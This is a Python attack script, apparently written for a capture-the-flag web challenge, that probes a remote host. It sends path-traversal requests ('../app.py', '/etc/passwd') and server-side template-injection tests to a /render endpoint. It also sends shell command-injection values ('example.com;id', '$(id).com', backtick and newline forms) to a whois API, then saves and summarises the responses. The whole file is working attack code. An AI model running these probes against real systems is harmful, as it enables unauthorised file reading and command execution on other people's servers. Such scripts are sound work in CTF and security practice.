#!/usr/bin/env python3
import re
import urllib.parse
import urllib.request
from pathlib import Path

BASE = "http://13e9b7b5e25940d4984da5247fa09d900.chal2.teagod.tech:8003"
OUT = Path(__file__).resolve().parent / "app_probe"
OUT.mkdir(exist_ok=True)

def get(path, params=None):
    url = urllib.parse.urljoin(BASE + "/", path)
    if params:
        url += "?" + urllib.parse.urlencode(params)
    req = urllib.request.Request(url, headers={"User-Agent": "codex-ctf-probe"})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, dict(r.headers), r.read()
    except Exception as e:
        return None, {"error": repr(e)}, b""

def post(path, data):
    url = urllib.parse.urljoin(BASE + "/", path)
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body, headers={
        "User-Agent": "codex-ctf-probe",
        "Content-Type": "application/x-www-form-urlencoded",
    }, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, dict(r.headers), r.read()
    except Exception as e:
        return None, {"error": repr(e)}, b""

tests = []
for tpl in [
    "about", "style", "index", "base",
    "../app.py", "../../app.py", "/etc/passwd",
    "{{7*7}}", "${7*7}", "<%= 7*7 %>",
]:
    st, hd, body = get("/render", {"tpl": tpl})
    safe = re.sub(r"[^A-Za-z0-9_.-]+", "_", "tpl_" + tpl)[:80]
    (OUT / f"{safe}.txt").write_bytes(body)
    tests.append((f"GET render tpl={tpl!r}", st, hd.get("content-type"), len(body), body[:300].decode(errors="replace")))

for domain in [
    "example.com",
    "iana.org",
    "localhost",
    "127.0.0.1",
    "example.com;id",
    "example.com && id",
    "example.com|id",
    "$(id).com",
    "`id`.com",
    "example.com\nid",
    "NHNC{probe}.com",
]:
    st, hd, body = post("/api/whois", {"domain": domain})
    safe = re.sub(r"[^A-Za-z0-9_.-]+", "_", "whois_" + domain)[:80]
    (OUT / f"{safe}.txt").write_bytes(body)
    preview = body[:600].decode(errors="replace")
    tests.append((f"POST domain={domain!r}", st, hd.get("content-type"), len(body), preview))

with (OUT / "summary.txt").open("w", encoding="utf-8") as f:
    for name, st, ct, n, preview in tests:
        f.write(f"### {name}\nstatus={st} content-type={ct} bytes={n}\n{preview}\n\n")
print((OUT / "summary.txt").read_text())
